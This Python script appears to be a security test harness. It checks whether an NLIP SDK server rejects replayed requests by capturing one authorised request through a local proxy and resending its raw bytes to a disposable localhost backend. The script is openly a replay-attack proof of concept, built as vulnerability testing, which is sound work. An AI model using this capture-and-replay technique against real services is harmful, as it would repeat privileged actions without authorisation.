import http.client
import json
import os
import socket
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(os.environ['NLIP_SOURCE']).resolve()))
import httpx
from nlip_sdk import NLIPMessage, NLIPServer


class CanaryActionServer(NLIPServer):
    def __init__(self, identity):
        super().__init__(identity)
        self.executions = 0

    async def handle(self, request, session):
        if request.extract_text() == 'AUTHORIZE_CANARY_ACTION':
            self.executions += 1
            return NLIPMessage.text(f'canary-action-executed-{self.executions}')
        return NLIPMessage.text('public-status-ok')


def free_port():
    with socket.socket() as sock:
        sock.bind(('127.0.0.1', 0))
        return sock.getsockname()[1]


def wait_for_port(port):
    for _ in range(50):
        try:
            with socket.create_connection(('127.0.0.1', port), timeout=0.1):
                return
        except OSError:
            time.sleep(0.1)
    raise RuntimeError('Local NLIP server did not start')


def capturing_proxy(backend_port, captured):
    class Intermediary(BaseHTTPRequestHandler):
        def do_POST(self):
            raw = self.rfile.read(int(self.headers['Content-Length']))
            captured['path'] = self.path
            captured['raw_body'] = raw
            connection = http.client.HTTPConnection('127.0.0.1', backend_port, timeout=5)
            connection.request('POST', self.path, body=raw, headers={'Content-Type': 'application/json'})
            response = connection.getresponse()
            body = response.read()
            self.send_response(response.status)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            connection.close()

        def log_message(self, format, *args):
            pass

    return Intermediary


def serve(port):
    import uvicorn
    uvicorn.run(CanaryActionServer('trusted-agent').create_nlip_app(), host='127.0.0.1', port=port, log_level='error')


def main(replays=4):
    import multiprocessing

    backend_port = free_port()
    backend = multiprocessing.Process(target=serve, args=(backend_port,))
    backend.start()
    captured = {}
    try:
        wait_for_port(backend_port)
        proxy = ThreadingHTTPServer(('127.0.0.1', 0), capturing_proxy(backend_port, captured))
        thread = threading.Thread(target=proxy.serve_forever, daemon=True)
        thread.start()
        try:
            original = httpx.post(f'http://127.0.0.1:{proxy.server_port}/nlip',
                                   json=NLIPMessage.text('AUTHORIZE_CANARY_ACTION').to_dict(), timeout=5)
            original_reply = NLIPMessage.model_validate(original.json()).extract_text()
            replay_replies = []
            for _ in range(replays):
                direct = httpx.post(f'http://127.0.0.1:{backend_port}/nlip',
                                     content=captured['raw_body'], headers={'Content-Type': 'application/json'}, timeout=5)
                replay_replies.append(NLIPMessage.model_validate(direct.json()).extract_text())
            print(json.dumps({
                'scope': 'disposable localhost NLIP server, captured-and-replayed raw request bytes',
                'model_invoked': False,
                'real_data_or_side_effects': False,
                'attack': 'replay the exact captured request bytes, unmodified, directly at the backend, bypassing the original client',
                'original_reply': original_reply,
                'replay_count': replays,
                'replay_replies': replay_replies,
                'distinct_action_executions_observed': len(set(replay_replies + [original_reply])),
                'expected_if_replay_protected': 'subsequent replays should be rejected (duplicate/stale session or nonce), so replies after the first should not show a new execution count',
                'success': len(set(replay_replies)) == replays and all(r != original_reply for r in replay_replies),
            }, indent=2))
        finally:
            proxy.shutdown()
            proxy.server_close()
            thread.join(5)
    finally:
        backend.terminate()
        backend.join(5)


if __name__ == '__main__':
    main()
